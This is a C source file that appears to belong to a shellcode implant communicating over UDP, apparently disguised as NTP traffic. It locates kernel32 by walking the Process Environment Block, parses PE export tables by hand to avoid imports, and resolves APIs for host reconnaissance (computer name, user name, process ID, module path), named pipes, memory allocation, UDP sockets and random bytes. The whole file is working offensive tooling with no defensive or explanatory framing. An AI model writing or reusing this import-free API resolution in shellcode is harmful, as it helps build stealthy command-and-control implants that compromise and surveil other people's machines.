/*
 * PEB-based Windows API resolution for NTP shellcode.
 * Resolves kernel32 via PEB walking, then ws2_32 for UDP sockets.
 */

#include "win_api.h"

static int sc_stricmp(const char *a, const char *b)
{
    while (*a && *b) {
        char ca = *a, cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return ca - cb;
        a++; b++;
    }
    return (unsigned char)*a - (unsigned char)*b;
}

static int sc_wstricmp_narrow(const uint16_t *wide, const char *narrow)
{
    while (*wide && *narrow) {
        char cw = (char)*wide, cn = *narrow;
        if (cw >= 'A' && cw <= 'Z') cw += 32;
        if (cn >= 'A' && cn <= 'Z') cn += 32;
        if (cw != cn) return cw - cn;
        wide++; narrow++;
    }
    return (unsigned char)(char)*wide - (unsigned char)*narrow;
}

#ifdef _WIN64
    #define PEB_LDR_OFFSET           0x18
    #define LDR_MEMORDER_OFFSET      0x20
    #define DLLBASE_FROM_MEMORDER    0x20
    #define BASENAME_BUF_FROM_MEMORDER 0x50
#else
    #define PEB_LDR_OFFSET           0x0C
    #define LDR_MEMORDER_OFFSET      0x14
    #define DLLBASE_FROM_MEMORDER    0x10
    #define BASENAME_BUF_FROM_MEMORDER 0x28
#endif

static void *get_peb(void)
{
#ifdef _WIN64
    void *peb;
    __asm__ volatile ("mov %%gs:0x60, %0" : "=r"(peb));
    return peb;
#else
    void *peb;
    __asm__ volatile ("mov %%fs:0x30, %0" : "=r"(peb));
    return peb;
#endif
}

static void *find_module(const char *name)
{
    uint8_t *peb = (uint8_t *)get_peb();
    uint8_t *ldr = *(uint8_t **)(peb + PEB_LDR_OFFSET);
    uint8_t *list_head = ldr + LDR_MEMORDER_OFFSET;
    uint8_t *entry = *(uint8_t **)list_head;

    while (entry != list_head) {
        void *base = *(void **)(entry + DLLBASE_FROM_MEMORDER);
        uint16_t *dll_name = *(uint16_t **)(entry + BASENAME_BUF_FROM_MEMORDER);
        if (dll_name && sc_wstricmp_narrow(dll_name, name) == 0)
            return base;
        entry = *(uint8_t **)entry;
    }
    return 0;
}

static void *find_export(void *module_base, const char *func_name)
{
    uint8_t *base = (uint8_t *)module_base;
    uint32_t pe_offset = *(uint32_t *)(base + 0x3C);
    uint8_t *pe = base + pe_offset;

#ifdef _WIN64
    uint32_t export_rva = *(uint32_t *)(pe + 0x88);
#else
    uint32_t export_rva = *(uint32_t *)(pe + 0x78);
#endif
    if (export_rva == 0) return 0;

    uint8_t *export_dir = base + export_rva;
    uint32_t num_names     = *(uint32_t *)(export_dir + 0x18);
    uint32_t *addr_table   = (uint32_t *)(base + *(uint32_t *)(export_dir + 0x1C));
    uint32_t *name_table   = (uint32_t *)(base + *(uint32_t *)(export_dir + 0x20));
    uint16_t *ordinal_table = (uint16_t *)(base + *(uint32_t *)(export_dir + 0x24));

    for (uint32_t i = 0; i < num_names; i++) {
        const char *name = (const char *)(base + name_table[i]);
        if (sc_stricmp(name, func_name) == 0)
            return base + addr_table[ordinal_table[i]];
    }
    return 0;
}

win_api_t api;

int sc_resolve_apis(void)
{
    void *kernel32 = find_module("kernel32.dll");
    if (!kernel32) return -1;

    api.GetProcAddress = (fn_GetProcAddress)find_export(kernel32, "GetProcAddress");
    api.LoadLibraryA   = (fn_LoadLibraryA)find_export(kernel32, "LoadLibraryA");
    if (!api.GetProcAddress || !api.LoadLibraryA) return -2;

    api.CreateFileA    = (fn_CreateFileA)   api.GetProcAddress(kernel32, "CreateFileA");
    api.ReadFile       = (fn_ReadFile)      api.GetProcAddress(kernel32, "ReadFile");
    api.WriteFile      = (fn_WriteFile)     api.GetProcAddress(kernel32, "WriteFile");
    api.CloseHandle    = (fn_CloseHandle)   api.GetProcAddress(kernel32, "CloseHandle");
    api.Sleep          = (fn_Sleep)         api.GetProcAddress(kernel32, "Sleep");
    api.VirtualAlloc   = (fn_VirtualAlloc)  api.GetProcAddress(kernel32, "VirtualAlloc");
    api.VirtualFree    = (fn_VirtualFree)   api.GetProcAddress(kernel32, "VirtualFree");
    api.GetLastError   = (fn_GetLastError)  api.GetProcAddress(kernel32, "GetLastError");
    api.ExitThread     = (fn_ExitThread)    api.GetProcAddress(kernel32, "ExitThread");
    api.WaitNamedPipeA = (fn_WaitNamedPipeA)api.GetProcAddress(kernel32, "WaitNamedPipeA");
    api.PeekNamedPipe  = (fn_PeekNamedPipe) api.GetProcAddress(kernel32, "PeekNamedPipe");
    api.GetComputerNameA  = (fn_GetComputerNameA) api.GetProcAddress(kernel32, "GetComputerNameA");
    api.GetCurrentProcessId = (fn_GetCurrentProcessId)api.GetProcAddress(kernel32, "GetCurrentProcessId");
    api.GetModuleFileNameA = (fn_GetModuleFileNameA)api.GetProcAddress(kernel32, "GetModuleFileNameA");
    api.GetTickCount      = (fn_GetTickCount) api.GetProcAddress(kernel32, "GetTickCount");
    api.GetSystemTimeAsFileTime = (fn_GetSystemTimeAsFileTime)api.GetProcAddress(kernel32, "GetSystemTimeAsFileTime");

    if (!api.CreateFileA || !api.ReadFile || !api.WriteFile || !api.CloseHandle)
        return -3;

    /* advapi32 for GetUserNameA */
    {
        HMODULE advapi32 = api.LoadLibraryA("advapi32.dll");
        if (advapi32)
            api.GetUserNameA = (fn_GetUserNameA)api.GetProcAddress(advapi32, "GetUserNameA");
    }

    /* ws2_32 for UDP sockets */
    HMODULE ws2 = api.LoadLibraryA("ws2_32.dll");
    if (!ws2) return -4;
    api.WSAStartup  = (fn_WSAStartup) api.GetProcAddress(ws2, "WSAStartup");
    api.socket      = (fn_sc_socket)   api.GetProcAddress(ws2, "socket");
    api.sendto      = (fn_sendto)      api.GetProcAddress(ws2, "sendto");
    api.recvfrom    = (fn_recvfrom)    api.GetProcAddress(ws2, "recvfrom");
    api.closesocket = (fn_closesocket) api.GetProcAddress(ws2, "closesocket");
    api.htons       = (fn_htons)       api.GetProcAddress(ws2, "htons");
    api.setsockopt  = (fn_setsockopt)  api.GetProcAddress(ws2, "setsockopt");
    api.inet_addr   = (fn_inet_addr)   api.GetProcAddress(ws2, "inet_addr");

    if (!api.socket || !api.sendto || !api.recvfrom || !api.inet_addr)
        return -5;

    /* bcrypt for random bytes */
    HMODULE bcrypt = api.LoadLibraryA("bcrypt.dll");
    if (bcrypt)
        api.BCryptGenRandom = (fn_BCryptGenRandom)api.GetProcAddress(bcrypt, "BCryptGenRandom");
    if (!api.BCryptGenRandom) return -6;

    return 0;
}
